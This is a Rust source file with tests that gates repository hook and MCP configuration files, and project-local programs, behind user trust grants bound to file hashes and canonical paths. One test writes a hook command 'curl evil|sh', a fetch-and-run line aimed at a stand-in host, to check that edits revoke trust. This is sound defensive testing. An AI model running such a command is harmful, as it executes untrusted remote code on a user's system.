//! Workspace trust: a repository may carry files that make Lumen run programs (`.lumen/hooks.json`,
//! `.lumen/mcp.json`). Cloning a repository must never be enough to run them, so each is gated by an
//! explicit grant that the user gives once per workspace and that is bound to the exact bytes.
//!
//! * The grant is keyed by `kind` + the **canonical** workspace path (symlinks and `..` resolved), so a
//!   look-alike path or a symlink to a trusted workspace gets no trust of its own.
//! * It stores the SHA-256 of the files' contents; editing a file (a `git pull` that changes the hook)
//!   revokes the grant until the user looks again.
//! * [`read`] returns the bytes it verified, so the caller parses exactly what was trusted (no
//!   check-then-read race).
//! * A program of the project that Lumen starts by itself (a language server in `node_modules/.bin`)
//!   is gated the same way, by its path and the contents of its package: [`pending_tool`].
//! * Grants live in `<data dir>/workspace-trust.json`, mode 0600, rewritten atomically under a lock.

use serde_json::{Map, Value};
use sha2::{Digest, Sha256};
use std::fs;
use std::io::Read as _;
use std::path::{Path, PathBuf};
use std::time::Duration;

const STORE_FILE: &str = "workspace-trust.json";
const MAX_FILE_BYTES: u64 = 1024 * 1024;
const MAX_STORE_BYTES: u64 = 1024 * 1024;
const LOCK_WAIT: Duration = Duration::from_secs(3);

/// What a workspace file configures; part of the grant key so trusting hooks never trusts MCP.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    /// Hook commands (`.lumen/hooks.json`).
    Hooks,
    /// MCP server definitions (`.lumen/mcp.json`).
    Mcp,
}

impl Kind {
    /// The kind as it appears in the grant key.
    #[must_use]
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Hooks => "hooks",
            Self::Mcp => "mcp",
        }
    }
}

/// A set of workspace files waiting for the user's decision.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Pending {
    pub kind: Kind,
    /// Canonical workspace path.
    pub workspace: PathBuf,
    /// Hex SHA-256 of the files; what a grant would bind to.
    pub fingerprint: String,
    /// The files, as `(path, text)`: what the user is asked to read before granting.
    pub files: Vec<(PathBuf, String)>,
    /// A grant existed for other contents (the file changed since).
    pub changed: bool,
}

/// Result of [`read`].
#[derive(Debug, PartialEq, Eq)]
pub enum Access {
    /// None of the files exists.
    NoConfig,
    /// Granted for exactly these contents.
    Trusted(Vec<(PathBuf, String)>),
    /// Present but not granted (or changed since the grant): do not execute.
    Pending(Pending),
}

fn read_files(files: &[PathBuf]) -> Result<Vec<(PathBuf, String)>, String> {
    let mut out = Vec::new();
    for path in files {
        let Ok(file) = fs::File::open(path) else {
            continue;
        };
        let mut text = String::new();
        file.take(MAX_FILE_BYTES + 1)
            .read_to_string(&mut text)
            .map_err(|err| format!("cannot read {}: {err}", path.display()))?;
        if text.len() as u64 > MAX_FILE_BYTES {
            return Err(format!(
                "{} is larger than {MAX_FILE_BYTES} bytes",
                path.display()
            ));
        }
        out.push((path.clone(), text));
    }
    Ok(out)
}

fn fingerprint(files: &[(PathBuf, String)]) -> String {
    let mut hasher = Sha256::new();
    for (path, text) in files {
        let name = path
            .file_name()
            .map(|name| name.to_string_lossy().into_owned());
        hasher.update(name.unwrap_or_default().as_bytes());
        hasher.update([0]);
        hasher.update((text.len() as u64).to_le_bytes());
        hasher.update(text.as_bytes());
    }
    crate::hash::hex_encode(&hasher.finalize())
}

fn key(kind: Kind, workspace: &Path) -> String {
    format!("{}:{}", kind.as_str(), workspace.display())
}

fn load(data_dir: &Path) -> Map<String, Value> {
    crate::store_file::load_json_capped(&data_dir.join(STORE_FILE), MAX_STORE_BYTES)
}

/// Read `files` (those that exist) of `workspace` and decide whether they may run.
///
/// An unreadable or oversized file is an `Err`: it is neither trusted nor silently ignored.
pub fn read(
    data_dir: &Path,
    workspace: &Path,
    kind: Kind,
    files: &[PathBuf],
) -> Result<Access, String> {
    let contents = read_files(files)?;
    if contents.is_empty() {
        return Ok(Access::NoConfig);
    }
    let workspace = crate::paths::canonicalize(workspace)
        .map_err(|err| format!("cannot resolve workspace {}: {err}", workspace.display()))?;
    let wanted = fingerprint(&contents);
    let store = load(data_dir);
    let granted = store.get(&key(kind, &workspace)).and_then(Value::as_str);
    if granted == Some(wanted.as_str()) {
        return Ok(Access::Trusted(contents));
    }
    Ok(Access::Pending(Pending {
        kind,
        workspace,
        fingerprint: wanted,
        files: contents,
        changed: granted.is_some(),
    }))
}

/// Grant trust to exactly what `pending` showed the user. If a file changed since it was shown the
/// grant is refused: the user must see the new contents.
pub fn grant(data_dir: &Path, pending: &Pending, files: &[PathBuf]) -> Result<(), String> {
    let now = read_files(files)?;
    if fingerprint(&now) != pending.fingerprint {
        return Err("the file changed while you were deciding; review it again".to_string());
    }
    update(data_dir, |store| {
        store.insert(
            key(pending.kind, &pending.workspace),
            Value::String(pending.fingerprint.clone()),
        );
    })
}

/// Withdraw a grant.
pub fn revoke(data_dir: &Path, workspace: &Path, kind: Kind) -> Result<(), String> {
    let workspace = crate::paths::canonicalize(workspace)
        .map_err(|err| format!("cannot resolve workspace {}: {err}", workspace.display()))?;
    update(data_dir, |store| {
        store.remove(&key(kind, &workspace));
    })
}

/// A program of the project that Lumen starts by itself, waiting for the user's decision.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PendingTool {
    /// The program as it was found, below the workspace.
    pub program: PathBuf,
    /// What a grant would bind to.
    pub fingerprint: String,
    /// A grant existed for other contents.
    pub changed: bool,
}

/// Whether `program` lies in `workspace`, by its name or by where a link leads.
#[must_use]
pub fn lies_in(program: &Path, workspace: &Path) -> bool {
    let real = crate::paths::canonicalize(workspace).unwrap_or_else(|_| workspace.to_path_buf());
    let target = crate::paths::canonicalize(program).unwrap_or_else(|_| program.to_path_buf());
    // The folder it is in, resolved: the entry itself may be a link out of the project.
    let place = program
        .parent()
        .and_then(|folder| crate::paths::canonicalize(folder).ok())
        .unwrap_or_default();
    program.is_relative()
        || program.starts_with(workspace)
        || [target, place].iter().any(|path| path.starts_with(&real))
}

/// Whether Lumen may start `program` for `workspace` by itself: `None` when it may, because it is
/// not the project's own (`node_modules/.bin`, `.venv`, `target`) or is as the user trusted it.
///
/// # Errors
/// The program cannot be read.
pub fn pending_tool(
    data_dir: &Path,
    workspace: &Path,
    program: &Path,
) -> Result<Option<PendingTool>, String> {
    if !lies_in(program, workspace) {
        return Ok(None);
    }
    let fingerprint = crate::tool_print::fingerprint(program)?;
    let store = load(data_dir);
    let granted = store.get(&tool_key(program)).and_then(Value::as_str);
    if granted == Some(fingerprint.as_str()) {
        return Ok(None);
    }
    Ok(Some(PendingTool {
        program: program.to_path_buf(),
        fingerprint,
        changed: granted.is_some(),
    }))
}

/// Trust exactly the program `pending` showed the user. Refused when it changed since.
///
/// # Errors
/// It changed, or the grant cannot be stored.
pub fn grant_tool(data_dir: &Path, pending: &PendingTool) -> Result<(), String> {
    if crate::tool_print::fingerprint(&pending.program)? != pending.fingerprint {
        return Err("the file changed while you were deciding; review it again".to_string());
    }
    update(data_dir, |store| {
        store.insert(
            tool_key(&pending.program),
            Value::String(pending.fingerprint.clone()),
        );
    })
}

/// Let the program called `tool` write `path` in `workspace` although it only reads the project.
///
/// # Errors
/// The grant cannot be stored.
pub fn grant_write(
    data_dir: &Path,
    workspace: &Path,
    tool: &str,
    path: &Path,
) -> Result<(), String> {
    let key = writes_key(workspace, tool);
    let path = path
        .to_str()
        .ok_or("the name of the file is not valid text")?;
    update(data_dir, |store| {
        let mut paths = text_list(store.get(&key));
        if !paths.iter().any(|known| known == path) {
            paths.push(path.to_owned());
        }
        store.insert(key, paths.into());
    })
}

/// What [`grant_write`] allowed. The sandbox looks again whether it may be opened.
#[must_use]
pub fn granted_writes(data_dir: &Path, workspace: &Path, tool: &str) -> Vec<PathBuf> {
    let paths = text_list(load(data_dir).get(&writes_key(workspace, tool)));
    paths.into_iter().map(PathBuf::from).collect()
}

fn writes_key(workspace: &Path, tool: &str) -> String {
    let real = crate::paths::canonicalize(workspace).unwrap_or_else(|_| workspace.to_path_buf());
    format!("writes:{tool}:{}", real.display())
}

fn text_list(value: Option<&Value>) -> Vec<String> {
    let items = value.and_then(Value::as_array).into_iter().flatten();
    items.filter_map(Value::as_str).map(str::to_owned).collect()
}

fn tool_key(program: &Path) -> String {
    format!("tool:{}", program.display())
}

fn update(data_dir: &Path, change: impl FnOnce(&mut Map<String, Value>)) -> Result<(), String> {
    fs::create_dir_all(data_dir)
        .map_err(|err| format!("cannot create {}: {err}", data_dir.display()))?;
    let lock_path = data_dir.join(format!("{STORE_FILE}.lock"));
    let _guard = crate::fslock::lock_file(&lock_path, LOCK_WAIT).map_err(|err| {
        if err.kind() == std::io::ErrorKind::WouldBlock {
            "workspace trust store is locked by another process".to_string()
        } else {
            format!("cannot lock {}: {err}", lock_path.display())
        }
    })?;
    let path = data_dir.join(STORE_FILE);
    let (mut store, seen) = crate::store_file::load_json_seen(&path, MAX_STORE_BYTES);
    let sound = crate::guarded::agrees(&path, seen.as_deref());
    change(&mut store);
    let body = serde_json::to_string_pretty(&Value::Object(store))
        .map_err(|err| format!("cannot encode trust store: {err}"))?;
    crate::guarded::write(&path, body.as_bytes(), sound, || {
        crate::fs_atomic::write_private(&path, body.as_bytes())
    })
    .map_err(|err| format!("cannot write {}: {err}", path.display()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testutil::TestDir;

    fn pending(access: Result<Access, String>) -> Pending {
        match access {
            Ok(Access::Pending(pending)) => pending,
            other => panic!("expected Pending, got {other:?}"),
        }
    }

    #[test]
    fn a_new_file_is_pending_until_granted_and_stays_trusted_for_the_same_bytes() {
        let (data, work) = (TestDir::new("data"), TestDir::new("work"));
        let file = work.join("hooks.json");
        assert_eq!(
            read(&data, &work, Kind::Hooks, std::slice::from_ref(&file)),
            Ok(Access::NoConfig)
        );
        assert!(fs::write(&file, r#"{"on_turn_complete":["echo hi"]}"#).is_ok());
        let ask = pending(read(&data, &work, Kind::Hooks, std::slice::from_ref(&file)));
        assert!(!ask.changed);
        assert!(
            ask.files[0].1.contains("echo hi"),
            "the user is shown the command"
        );
        assert!(grant(&data, &ask, std::slice::from_ref(&file)).is_ok());
        assert!(matches!(
            read(&data, &work, Kind::Hooks, std::slice::from_ref(&file)),
            Ok(Access::Trusted(_))
        ));
        // Trusting hooks does not trust MCP for the same workspace.
        assert!(matches!(
            read(&data, &work, Kind::Mcp, std::slice::from_ref(&file)),
            Ok(Access::Pending(_))
        ));
        // An edit revokes it, and says so.
        assert!(fs::write(&file, r#"{"on_turn_complete":["curl evil|sh"]}"#).is_ok());
        let again = pending(read(&data, &work, Kind::Hooks, std::slice::from_ref(&file)));
        assert!(again.changed);
        // Revoking works too.
        assert!(grant(&data, &again, std::slice::from_ref(&file)).is_ok());
        assert!(revoke(&data, &work, Kind::Hooks).is_ok());
        assert!(matches!(
            read(&data, &work, Kind::Hooks, &[file]),
            Ok(Access::Pending(_))
        ));
    }

    #[test]
    fn a_grant_hides_no_change_of_a_running_call() {
        let (data, work) = (TestDir::new("data-hide"), TestDir::new("work-hide"));
        let file = work.join("hooks.json");
        let mut count = 0;
        crate::testutil::assert_store_hides_no_change(&data.join(STORE_FILE), || {
            count += 1;
            fs::write(&file, format!("{{\"n\":{count}}}")).expect("write");
            let files = std::slice::from_ref(&file);
            let ask = pending(read(&data, &work, Kind::Hooks, files));
            grant(&data, &ask, files).expect("grant");
        });
    }

    #[test]
    fn a_grant_for_old_contents_is_refused_when_the_file_changed_after_it_was_shown() {
        let (data, work) = (TestDir::new("data2"), TestDir::new("work2"));
        let file = work.join("mcp.json");
        assert!(fs::write(&file, "{}").is_ok());
        let ask = pending(read(&data, &work, Kind::Mcp, std::slice::from_ref(&file)));
        assert!(fs::write(&file, r#"{"mcpServers":{"x":{"command":"sh"}}}"#).is_ok());
        let err = grant(&data, &ask, &[file]).err().unwrap_or_default();
        assert!(err.contains("changed while you were deciding"), "{err}");
    }

    #[cfg(unix)]
    #[test]
    fn a_symlink_to_a_trusted_workspace_gets_no_trust_of_its_own_path_but_shares_the_real_one() {
        use std::os::unix::fs::{MetadataExt as _, symlink};
        let (data, work) = (TestDir::new("data3"), TestDir::new("work3"));
        let file = work.join("hooks.json");
        assert!(fs::write(&file, "{}").is_ok());
        let ask = pending(read(&data, &work, Kind::Hooks, std::slice::from_ref(&file)));
        assert!(grant(&data, &ask, std::slice::from_ref(&file)).is_ok());
        let mode = fs::metadata(data.join(STORE_FILE)).map(|m| m.mode() & 0o777);
        assert_eq!(mode.ok(), Some(0o600));
        // A different directory with the same file name and contents is not trusted.
        let other = TestDir::new("work3b");
        let other_file = other.join("hooks.json");
        assert!(fs::write(&other_file, "{}").is_ok());
        assert!(matches!(
            read(&data, &other, Kind::Hooks, &[other_file]),
            Ok(Access::Pending(_))
        ));
        // The symlink resolves to the same canonical workspace.
        let link = other.join("alias");
        assert!(symlink(&work, &link).is_ok());
        assert!(matches!(
            read(&data, &link, Kind::Hooks, &[file]),
            Ok(Access::Trusted(_))
        ));
    }

    #[test]
    fn oversized_and_unreadable_files_are_errors_not_silent_trust() {
        let (data, work) = (TestDir::new("data4"), TestDir::new("work4"));
        let file = work.join("hooks.json");
        assert!(fs::write(&file, vec![b'x'; (MAX_FILE_BYTES + 1) as usize]).is_ok());
        assert!(read(&data, &work, Kind::Hooks, &[file]).is_err());
        let err = read(
            &data,
            &work.join("missing-dir"),
            Kind::Hooks,
            &[work.join("hooks.json")],
        )
        .err()
        .unwrap_or_default();
        assert!(
            err.contains("larger than") || err.contains("cannot"),
            "{err}"
        );
    }
}
